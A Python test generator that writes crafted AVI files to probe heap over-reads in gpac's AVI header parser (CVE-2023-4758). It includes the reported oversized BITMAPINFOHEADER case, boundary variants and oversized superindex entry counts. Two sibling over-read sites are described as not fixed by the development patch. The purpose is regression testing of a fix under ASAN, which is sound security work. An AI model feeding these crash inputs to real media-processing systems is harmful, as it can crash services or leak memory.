#!/usr/bin/env python3
"""Generate crafted AVI files that probe the hdrl-parse invariant of
avi_parse_input_file (src/media_tools/avilib.c) for gpac.cve-2023-4758.

Usage: python3 avihdr_gen.py OUTDIR

The invariant: every read from the hdrl buffer (allocated hdrl_len bytes)
must stay within [0, hdrl_len). The reported failure (CVE-2023-4758,
upstream fix 193633b16 "fixed #2573") violates it at three read sites that
use an attacker-controlled size/count field as a read length without a
bound: the strf/vids BITMAPINFOHEADER copy of bih.bi_size bytes, and the
video and audio indx superindex entry loops of nEntriesInUse*16 bytes.

The avih and strh/vids chunk bodies are taken verbatim from the dataset
PoC (/testcase/crash4) so the generated files reach the same branches.
Each case wraps a crafted hdrl LIST (payload = avih + one or two strl
LISTs) in a minimal RIFF/AVI with a movi LIST, so MP4Box feeds it to
avi_parse_input_file.

Cases (file name -> what it probes):
  poc_bih        strf bih.bi_size huge (the reported site)         base ASAN, dev OK
  bih_fit        strf bih.bi_size = 40 (fits)                      base OK,   dev OK
  bih_edge_over  strf bih.bi_size = (hdrl_len - i) + 4 (just over) base ASAN, dev OK
  bih_edge_fit   strf bih.bi_size = (hdrl_len - i) (just fits)     base OK,   dev OK
  vindx_big      video indx nEntriesInUse large                    base ASAN, dev OK
  aindx_big      audio indx nEntriesInUse large                    base ASAN, dev OK
  strh_trunc     strh/vids last in a truncated hdrl (60-byte copy) base ASAN, dev ASAN (sibling, not fixed)
  bihfirst_trunc strf last with <40 trailing bytes (first 40-byte  base ASAN, dev ASAN (sibling, not fixed)
                 bih copy, before the dev patch's bi_size check)
Case classes are the probe's own prediction; the observed class comes from
running them, not from this file.
"""
import struct
import sys
from pathlib import Path

HERE = Path(__file__).resolve().parent
# PoC bodies, extracted once from /testcase/crash4 and embedded so the
# generator needs no container. avih payload = crash4[0x24:0x24+56];
# strh/vids payload = crash4[0x6c:0x6c+56].
AVIH = bytes.fromhex(
    "409c0000a8610000000000001009000001000000000000000100000000001000"
    "f0000000f000000000000000000000000000000000000000")
STRH_VIDS = bytes.fromhex(
    "76696473464d50340000000000000000000000000100000019000000000000000100000000001000"
    "ffffffff0000000000000000f000f000")


def chunk(fourcc, payload):
    """A RIFF chunk: fourcc + le32(len) + payload, padded to even length."""
    body = fourcc + struct.pack("<I", len(payload)) + payload
    if len(body) % 2:
        body += b"\x00"
    return body


def lst(listtype, payload):
    return chunk(b"LIST", listtype + payload)


def bih_payload(bi_size, n_extra=0):
    """A BITMAPINFOHEADER body of 40 + n_extra bytes; bi_size is the first
    u32 (the attacker-controlled copy length of the reported site)."""
    body = struct.pack("<I", bi_size) + b"\x00" * (36 + n_extra)
    return body


def indx_payload(n_entries, w_longs=4, n_real_entries=0):
    """The body of an indx chunk after its 8-byte RIFF header. The parser
    reads the superindex starting at the chunk fourcc itself: fcc = the
    "indx" fourcc, dwSize = the chunk size field, then from this body
    wLongsPerEntry(2) bIndexSubType(1) bIndexType(1) nEntriesInUse(4)
    dwChunkId(4) reserved(12) then n_real_entries*16 bytes of entries. The
    entry loop reads n_entries*16 bytes, so n_entries > n_real_entries
    over-reads the hdrl buffer."""
    body = struct.pack("<H", w_longs)               # wLongsPerEntry
    body += bytes([0, 0])                           # bIndexSubType, bIndexType
    body += struct.pack("<I", n_entries)            # nEntriesInUse
    body += b"00dc"                                 # dwChunkId
    body += b"\x00" * 12                            # 3 * reserved
    body += b"\x00" * (16 * n_real_entries)
    return body


def strl(strf_body, extra=b""):
    """A strl LIST: strh/vids + strf + optional extra chunk (e.g. indx)."""
    payload = chunk(b"strh", STRH_VIDS)
    payload += chunk(b"strf", strf_body)
    payload += extra
    return lst(b"strl", payload)


def strl_audio(extra=b""):
    """A second strl whose strh marks lasttag auds, so a following indx
    enters the audio superindex branch; strf gives a minimal WAVEFORMATEX."""
    strh = b"auds" + b"\x00" * 52                   # fcc_type auds, 56 bytes
    payload = chunk(b"strh", strh)
    payload += chunk(b"strf", b"\x00" * 18)         # alWAVEFORMATEX size
    payload += extra
    return lst(b"strl", payload)


def riff(hdrl_payload, movi=b"\x00" * 8):
    body = b"AVI "
    body += lst(b"hdrl", hdrl_payload)
    body += lst(b"movi", movi)
    return chunk(b"RIFF", body)


def avih():
    return chunk(b"avih", AVIH)


def hdrl_len_of(hdrl_payload):
    # hdrl_len = LIST size - 4 = len(b"hdrl" + payload) - 4 = len(payload)
    return len(hdrl_payload)


def offset_i_of_strf(hdrl_payload):
    """Offset i (into hdrl_data) of the strf BITMAPINFOHEADER body, i.e.
    just after the strf chunk header. hdrl_data begins at the avih chunk."""
    # avih chunk + strl LIST header(12) + strh chunk(8+56) + strf header(8)
    return len(avih()) + 12 + (8 + len(STRH_VIDS)) + 8


def write(outdir, name, hdrl_payload, movi=b"\x00" * 8):
    data = riff(hdrl_payload, movi)
    (outdir / name).write_bytes(data)
    return len(data)


def main():
    outdir = Path(sys.argv[1])
    outdir.mkdir(parents=True, exist_ok=True)

    # A full hdrl (avih + strl) so the strf site sits mid-buffer with room.
    base_hdrl = avih() + strl(bih_payload(0))
    i_strf = offset_i_of_strf(base_hdrl)
    hlen = hdrl_len_of(base_hdrl)
    avail = hlen - i_strf            # bytes after i at the strf body

    manifest = []

    # 1. reported site: bih.bi_size huge
    write(outdir, "poc_bih.avi", avih() + strl(bih_payload(1 << 20)))
    manifest.append(("poc_bih", "strf bih.bi_size=1MiB (reported site)"))

    # 2. bih fits
    write(outdir, "bih_fit.avi", avih() + strl(bih_payload(40)))
    manifest.append(("bih_fit", "strf bih.bi_size=40 (fits)"))

    # 3. bih just over the boundary
    write(outdir, "bih_edge_over.avi", avih() + strl(bih_payload(avail + 4)))
    manifest.append(("bih_edge_over", f"strf bih.bi_size=avail+4={avail + 4}"))

    # 4. bih exactly at the boundary
    write(outdir, "bih_edge_fit.avi", avih() + strl(bih_payload(avail)))
    manifest.append(("bih_edge_fit", f"strf bih.bi_size=avail={avail}"))

    # 5. video indx with a large entry count, few real entries
    vindx = chunk(b"indx", indx_payload(4000, n_real_entries=1))
    write(outdir, "vindx_big.avi", avih() + strl(bih_payload(40), extra=vindx))
    manifest.append(("vindx_big", "video indx nEntriesInUse=4000"))

    # 6. audio indx with a large entry count (second strl, lasttag auds)
    aindx = chunk(b"indx", indx_payload(4000, n_real_entries=1))
    hdrl6 = avih() + strl(bih_payload(40)) + strl_audio(extra=aindx)
    write(outdir, "aindx_big.avi", hdrl6)
    manifest.append(("aindx_big", "audio indx nEntriesInUse=4000"))

    # 7. strh/vids as the last chunk of a short hdrl: the 60-byte struct
    #    copy and the fixed-offset reads run past hdrl_len (sibling site).
    short_hdrl = avih() + lst(b"strl", chunk(b"strh", STRH_VIDS))
    write(outdir, "strh_trunc.avi", short_hdrl)
    manifest.append(("strh_trunc", "strh/vids last, 60-byte copy over-reads"))

    # 8. strf as the last chunk with no body: the first 40-byte bih copy
    #    (before the dev patch's bi_size check) runs past hdrl_len.
    short_strf = avih() + lst(b"strl", chunk(b"strh", STRH_VIDS) + chunk(b"strf", b""))
    write(outdir, "bihfirst_trunc.avi", short_strf)
    manifest.append(("bihfirst_trunc", "strf last, first 40-byte bih copy over-reads"))

    with open(outdir / "MANIFEST", "w") as m:
        m.write(f"hdrl_len(base_hdrl)={hlen} i_strf={i_strf} avail={avail}\n")
        for name, desc in manifest:
            m.write(f"{name}: {desc}\n")
    print(f"wrote {len(manifest)} cases to {outdir}; hdrl_len={hlen} i_strf={i_strf} avail={avail}")


if __name__ == "__main__":
    main()
